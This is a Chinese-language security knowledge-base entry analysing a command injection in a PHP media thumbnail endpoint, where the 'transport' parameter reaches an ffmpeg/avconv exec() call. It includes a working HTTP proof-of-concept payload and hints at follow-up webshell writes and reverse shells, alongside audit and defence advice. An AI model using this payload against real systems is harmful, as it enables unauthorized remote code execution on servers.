---
id: web-php-rce-thumb-ffmpeg-rtsp-transport-command-injection
title: 媒体缩略图接口 ffmpeg/avconv 命令拼接注入：transport 参数 `||(...)#` 借 debug 回显执行 id
type: scenario
domain: web
path: web/php/rce
technique: php-thumb-ffmpeg-rtsp-transport-command-injection
tags:
- php
- rce
- command-injection
- ffmpeg
- avconv
- rtsp
- code-audit
- media
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1072
  verified_at: '2026-12-11T18:10:25+08:00'
  notes: 已对照全文与16张图片核对：Seay定位/modules/thumb/thumb.php的exec($cmd.2>&1,$output)/system sink(图02)、url base64_decode与debug/live分支(图03/05)、rtsp正则分支transport拼接(图04)、成功利用请求与avconv命令回显id(图06)、Windows ffmpeg.exe把注入当参数(图07/08)、无avconv时sh not found(图09)、本地bash验证(图10)均一致；已修正注入payload为原文实际形态||(echo [S];id;echo [E])#(原稿写成echo [ ]且URL编码缺空格)，KB与staging已同步；未实际复跑PoC
url: /docs/web/php/rce/web-php-rce-thumb-ffmpeg-rtsp-transport-command-injection/
draft: false
kb_aliases:
- thumb.php 命令注入
- ffmpeg 命令注入
- avconv 命令注入
- rtsp_transport 注入
- 媒体处理接口 RCE
- debug 回显命令执行
---

## 一句话结论

代码审计发现媒体平台缩略图接口 `/modules/thumb/thumb.php` 在 RTSP/USB 图像抓取分支里把 GET 参数 `transport` 直接拼进 `avconv/ffmpeg -rtsp_transport <transport> ...` 并经 `exec()` 执行，`debug=1` 时还会回显完整命令与 exec 输出；`url` 以 base64 传入且解码后需匹配 `rtsp:`/`/dev/` 才进入该分支，因此发送 `url=cnRzcDovL2Vr&debug=1&transport=||(echo '[S]';id;echo '[E]')#` 即可让 shell 在 avconv 失败后执行注入命令并回显 `id`。

## 原理

- **拼接点**：`if (preg_match('/^rtsp:/is',$url) || preg_match('/\/dev/',$url))` 分支中先构造 `-timelimit 15 -y -i "$url"`，随后 `if ($_GET['transport']) { $stream_options = '-rtsp_transport ' . $_GET['transport'] . ' ' . $stream_options; }`，最终 `$cmd = PATH_TO_FFMPEG . ' ' . $stream_options . ' ' . $img`——`transport` 完全可控且无过滤。
- **为什么能执行**：`exec($cmd.' 2>&1', $output)` 由 `/bin/sh -c` 解释执行，`||`、`;`、`#` 等 shell 元字符生效。payload `||(echo '[S]';id;echo '[E]')#` 让 `avconv -rtsp_transport` 因参数非法/不存在而失败，`||` 后的复合命令随即执行，`#` 注释掉后续 `-v verbose -timelimit 15 -y -i "rtsp://..."`，避免干扰。
- **分支进入条件**：`url` 先 `base64_decode`；`cnRzcDovL2Vr` 解码为 `rtsp://ek`，满足 `^rtsp:` 正则，才会走到含 `transport` 拼接的代码。
- **回显条件**：非 `live` 分支才走 `exec($cmd.' 2>&1',$output)`；`debug=1` 时先 `echo $cmd`，再 `echo "<hr><pre>".implode("\n",$output)."</pre>"` 并 `exit`，所以命令与输出都会出现在响应里，无需反弹即可验证。
- **环境边界（重要）**：并非所有实例都能利用——Windows 分支按 `IsWindows()` 使用 `ffmpeg.exe`，工具路径/引号处理不同时，注入串可能被 ffmpeg 当作参数（如 `-rtsp_transport || whoami #` 整体传给 ffmpeg）而不是独立 shell 命令；缺少 avconv 的主机上也可能只看到 `sh: 1: avconv: not found`。本地在 bash 中验证 `avconv -rtsp_transport ''||id;` 会先报 avconv 不存在再执行 `id`，说明“是否可打通”取决于 exec 的实际解释方式（是否经过 shell）与工具存在性，需要逐目标验证。
- **审计发现方式**：IDE 全局搜索 `exec(` 可能因文件被排除/调用方式而漏掉该文件，用 Seay 等规则型代码审计工具可定位 `exec($cmd.' 2>&1',$output)`、`system($cmd)` 等同文件多处 sink，再回到 IDE 人工确认数据流。

## 触发条件

- 可访问 `/modules/thumb/thumb.php`（或同类媒体抓图/缩略图接口），并可控 `url`、`transport` 参数。
- `url` 经 base64 解码后满足 `rtsp:` 前缀或包含 `/dev/`，进入拼接 `transport` 的分支。
- `exec()` 通过 shell 解释执行且注入串不被工具参数解析吞掉；目标存在 avconv/ffmpeg 或即使不存在也可由 `||`/`;` 先执行注入命令。
- `debug` 参数可开启（用于回显命令与输出；不开启时仍可盲执行或反弹）。

## 利用步骤

1. 探测接口与 debug 回显：`GET /modules/thumb/thumb.php?url=cnRzcDovL2Vr&debug=1`，响应中应出现 `avconv -rtsp_transport ... -timelimit 15 -y -i "rtsp://..."` 形式的完整命令，确认拼接点。
2. 注入 transport：`transport=||(echo '[S]';id;echo '[E]')#`（URL 编码 `%7C%7C%28echo+%27%5BS%5D%27%3Bid%3Becho+%27%5BE%5D%27%29%23`），与 `debug=1` 一起发送。
3. 观察响应：`[S]` 与 `[E]` 之间出现 `uid=...` 即命令执行成功；若只回显 `avconv: not found` 且无 id 输出，说明注入被当作工具参数或未走 shell，换目标/换注入语法（`;`、`|`、反引号、闭合 `"`）再试。
4. 验证后替换为写文件或反弹命令（`||(bash -c '...')#`、`||(echo ... > shell.php)#`），注意 URL 编码与命令长度。

## PoC

```http
GET /modules/thumb/thumb.php?url=cnRzcDovL2Vr&debug=1&transport=%7C%7C%28echo+%27%5BS%5D%27%3Bid%3Becho+%27%5BE%5D%27%29%23 HTTP/1.1
Host: target
```

响应命令构造与回显（示意）：

```
avconv -rtsp_transport ||(echo '[S]';id;echo '[E]')# -v verbose -timelimit 15 -y -i "rtsp://ek" -r 5 -f image2 -vframes 1 <img>
...
[S]
uid=1000(pi) gid=1000(pi) groups=1000(pi),4(adm),...
[E]
```

## 变体与关联

- `url` 参数本身以 `"` 包裹进 `-i "..."`，可尝试闭合双引号注入；`transport` 是最直接的未过滤点，另有多处 `exec($cmd)`/`system($cmd)` sink 与 `readfile`/`unlink` 文件操作，可按同样数据流审计。
- 与“文档预览接口把文件参数拼进 LibreOffice 命令”的命令注入同类（媒体/文档转换接口 + shell_exec），但本场景的注入点、工具（avconv/ffmpeg）与“参数可能被工具吞掉”的失败边界不同。
- Windows 部署调用 `PATH_TO_FFMPEG` 指向的 `ffmpeg.exe`，与 Linux 的 avconv 路径不同，PoC 需按目标系统调整。
- 代码审计工具与 IDE 搜索互补：规则工具能列出 sink 清单，IDE 用于确认变量来源与分支条件。

## 检测与防御

- 所有拼进命令行的外部输入使用 `escapeshellarg()`/`escapeshellcmd()`，`transport` 等枚举型参数按白名单（tcp/udp）校验，禁止任意字符串。
- 避免 `exec` 拼接，改用参数数组形式（如 `proc_open` 并逐参数传递）；FFmpeg 调用固定参数模板。
- 生产环境关闭 `debug` 分支与命令回显，错误信息不回传命令详情。
- 最小权限运行 Web/媒体进程，限制可执行工具路径；对 `thumb.php` 接口做访问控制与频率限制。
- 审计侧：将 `exec`/`system`/`shell_exec`/`proc_open` 等 sink 与 `$_GET/$_POST/$_REQUEST` 数据流关联扫描，注意 IDE 全局搜索可能漏文件时用规则型工具补充。
